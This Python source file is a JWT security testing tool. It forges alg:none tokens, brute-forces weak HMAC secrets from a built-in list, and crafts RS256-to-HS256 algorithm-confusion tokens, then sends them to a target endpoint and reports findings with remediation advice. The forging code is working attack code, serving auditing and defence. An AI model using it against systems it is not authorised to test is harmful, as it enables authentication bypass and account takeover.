"""
JWT Vulnerability Analyzer
Tests for algorithm confusion (none/HS256→RS256), weak secrets,
missing claims validation, and key confusion attacks.
"""

import base64
import hmac
import hashlib
import json
import sys
import argparse
import requests
from typing import Optional, Dict, List
from dataclasses import dataclass, asdict
from pathlib import Path


@dataclass
class JwtFinding:
    severity: str
    attack: str
    description: str
    evidence: str
    remediation: str


def b64url_decode(s: str) -> bytes:
    s += "=" * (-len(s) % 4)
    return base64.urlsafe_b64decode(s)


def b64url_encode(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def parse_jwt(token: str):
    parts = token.split(".")
    if len(parts) != 3:
        raise ValueError("Not a valid JWT (expected 3 parts)")
    header = json.loads(b64url_decode(parts[0]))
    payload = json.loads(b64url_decode(parts[1]))
    return header, payload, parts


# ---------------------------------------------------------------------------
# Attack modules
# ---------------------------------------------------------------------------

class JwtAttacker:
    def __init__(self, token: str, endpoint: str, session: requests.Session):
        self.token = token
        self.endpoint = endpoint
        self.session = session
        self.findings: List[JwtFinding] = []
        self.header, self.payload, self.parts = parse_jwt(token)

    def _test_token(self, crafted: str) -> Optional[requests.Response]:
        try:
            resp = self.session.get(
                self.endpoint,
                headers={"Authorization": f"Bearer {crafted}"},
                timeout=8,
            )
            return resp
        except requests.RequestException:
            return None

    def _add(self, severity, attack, description, evidence, remediation):
        self.findings.append(JwtFinding(severity, attack, description, evidence, remediation))

    # --- none algorithm ---

    def attack_none_algorithm(self):
        """Craft a token with alg=none and no signature."""
        for none_variant in ["none", "None", "NONE", "nOnE"]:
            h = {"alg": none_variant, "typ": "JWT"}
            crafted = (
                b64url_encode(json.dumps(h, separators=(",", ":")).encode())
                + "." +
                self.parts[1]
                + "."
            )
            resp = self._test_token(crafted)
            if resp and resp.status_code == 200:
                self._add(
                    "CRITICAL", "alg:none bypass",
                    "Server accepted a JWT with algorithm 'none' — signature validation disabled.",
                    f"alg={none_variant} accepted, status=200",
                    "Explicitly reject 'none' algorithm. Whitelist only RS256/ES256.",
                )
                print(f"  [CRITICAL] alg:none accepted with variant '{none_variant}'")
                return

    # --- weak secret brute-force ---

    def attack_weak_secret(self, wordlist: List[str]):
        """Try common secrets to forge a valid HS256 token."""
        header_b64 = self.parts[0]
        payload_b64 = self.parts[1]
        signing_input = f"{header_b64}.{payload_b64}".encode()

        for secret in wordlist:
            sig = hmac.new(secret.encode(), signing_input, hashlib.sha256).digest()
            if b64url_encode(sig) == self.parts[2]:
                self._add(
                    "CRITICAL", "Weak JWT secret",
                    f"JWT signed with weak/common secret '{secret}'.",
                    f"Secret cracked: '{secret}'",
                    "Use a cryptographically random secret of at least 256 bits. "
                    "Prefer RS256 (asymmetric) so the signing key is never shared.",
                )
                print(f"  [CRITICAL] Weak secret found: '{secret}'")
                return
        print(f"  [INFO] Secret not found in wordlist ({len(wordlist)} entries)")

    # --- algorithm confusion RS256→HS256 ---

    def attack_algorithm_confusion(self, public_key_pem: str):
        """
        If server uses RS256 but accepts HS256, the public key can be used as
        the HMAC secret to forge tokens.
        """
        try:
            signing_input = f"{self.parts[0]}.{self.parts[1]}".encode()
            sig = hmac.new(public_key_pem.encode(), signing_input, hashlib.sha256).digest()
            h = dict(self.header)
            h["alg"] = "HS256"
            crafted = (
                b64url_encode(json.dumps(h, separators=(",", ":")).encode())
                + "." + self.parts[1] + "."
                + b64url_encode(sig)
            )
            resp = self._test_token(crafted)
            if resp and resp.status_code == 200:
                self._add(
                    "CRITICAL", "Algorithm confusion (RS256→HS256)",
                    "Server accepted HS256 token signed with the RSA public key as HMAC secret.",
                    "RS256→HS256 confusion accepted, status=200",
                    "Reject algorithm changes between RS256 and HS256. "
                    "Fix the expected algorithm server-side; never derive it from the token header.",
                )
                print("  [CRITICAL] Algorithm confusion attack succeeded")
        except Exception as e:
            print(f"  [INFO] Algorithm confusion test skipped: {e}")

    # --- missing claims validation ---

    def check_claims(self):
        """Flag missing or weak claim validation."""
        issues = []
        if "exp" not in self.payload:
            issues.append("Missing 'exp' (expiry) claim — token never expires")
        if "aud" not in self.payload:
            issues.append("Missing 'aud' (audience) claim — token may be reused across services")
        if "iss" not in self.payload:
            issues.append("Missing 'iss' (issuer) claim — token origin unverifiable")

        for issue in issues:
            self._add(
                "MEDIUM", "Missing JWT claim",
                issue,
                f"Token payload: {json.dumps(self.payload)}",
                "Include and validate exp, aud, iss claims on every token.",
            )
            print(f"  [MEDIUM] {issue}")

    def run_all(self, wordlist: Optional[List[str]] = None, public_key_pem: Optional[str] = None):
        print("\n[*] JWT claim analysis")
        self.check_claims()
        print("\n[*] Testing alg:none bypass")
        self.attack_none_algorithm()
        if wordlist:
            print(f"\n[*] Brute-forcing JWT secret ({len(wordlist)} entries)")
            self.attack_weak_secret(wordlist)
        if public_key_pem:
            print("\n[*] Testing RS256→HS256 algorithm confusion")
            self.attack_algorithm_confusion(public_key_pem)
        return self.findings


# ---------------------------------------------------------------------------
# Default wordlist
# ---------------------------------------------------------------------------

DEFAULT_SECRETS = [
    "secret", "password", "changeme", "supersecret", "jwt_secret",
    "your-256-bit-secret", "your-secret-key", "mysecret", "qwerty",
    "123456", "admin", "key", "token", "jwttoken", "secret123",
    "p@ssw0rd", "letmein", "welcome1",
]

# ---------------------------------------------------------------------------
# CLI
# ---------------------------------------------------------------------------

def main():
    parser = argparse.ArgumentParser(description="JWT Vulnerability Analyzer")
    parser.add_argument("token", help="JWT token to analyze")
    parser.add_argument("--endpoint", required=True,
                        help="Endpoint to test crafted tokens against")
    parser.add_argument("--wordlist", help="File with secret candidates (one per line)")
    parser.add_argument("--pubkey", help="RSA public key PEM file for algorithm confusion test")
    parser.add_argument("--output", default="jwt-findings.json")
    args = parser.parse_args()

    print(f"[*] Analyzing token against {args.endpoint}")
    header, payload, _ = parse_jwt(args.token)
    print(f"    Header : {header}")
    print(f"    Payload: {payload}")

    wordlist = DEFAULT_SECRETS
    if args.wordlist:
        wordlist = Path(args.wordlist).read_text().splitlines()

    pubkey = None
    if args.pubkey:
        pubkey = Path(args.pubkey).read_text()

    session = requests.Session()
    attacker = JwtAttacker(args.token, args.endpoint, session)
    findings = attacker.run_all(wordlist=wordlist, public_key_pem=pubkey)

    print(f"\n{'='*60}")
    print(f"  JWT analysis complete — {len(findings)} finding(s)")
    print(f"{'='*60}")

    out = {
        "token_header": header,
        "token_payload": payload,
        "findings": [asdict(f) for f in findings],
    }
    Path(args.output).write_text(json.dumps(out, indent=2))
    print(f"Findings saved to {args.output}")

    if any(f.severity == "CRITICAL" for f in findings):
        sys.exit(1)


if __name__ == "__main__":
    main()
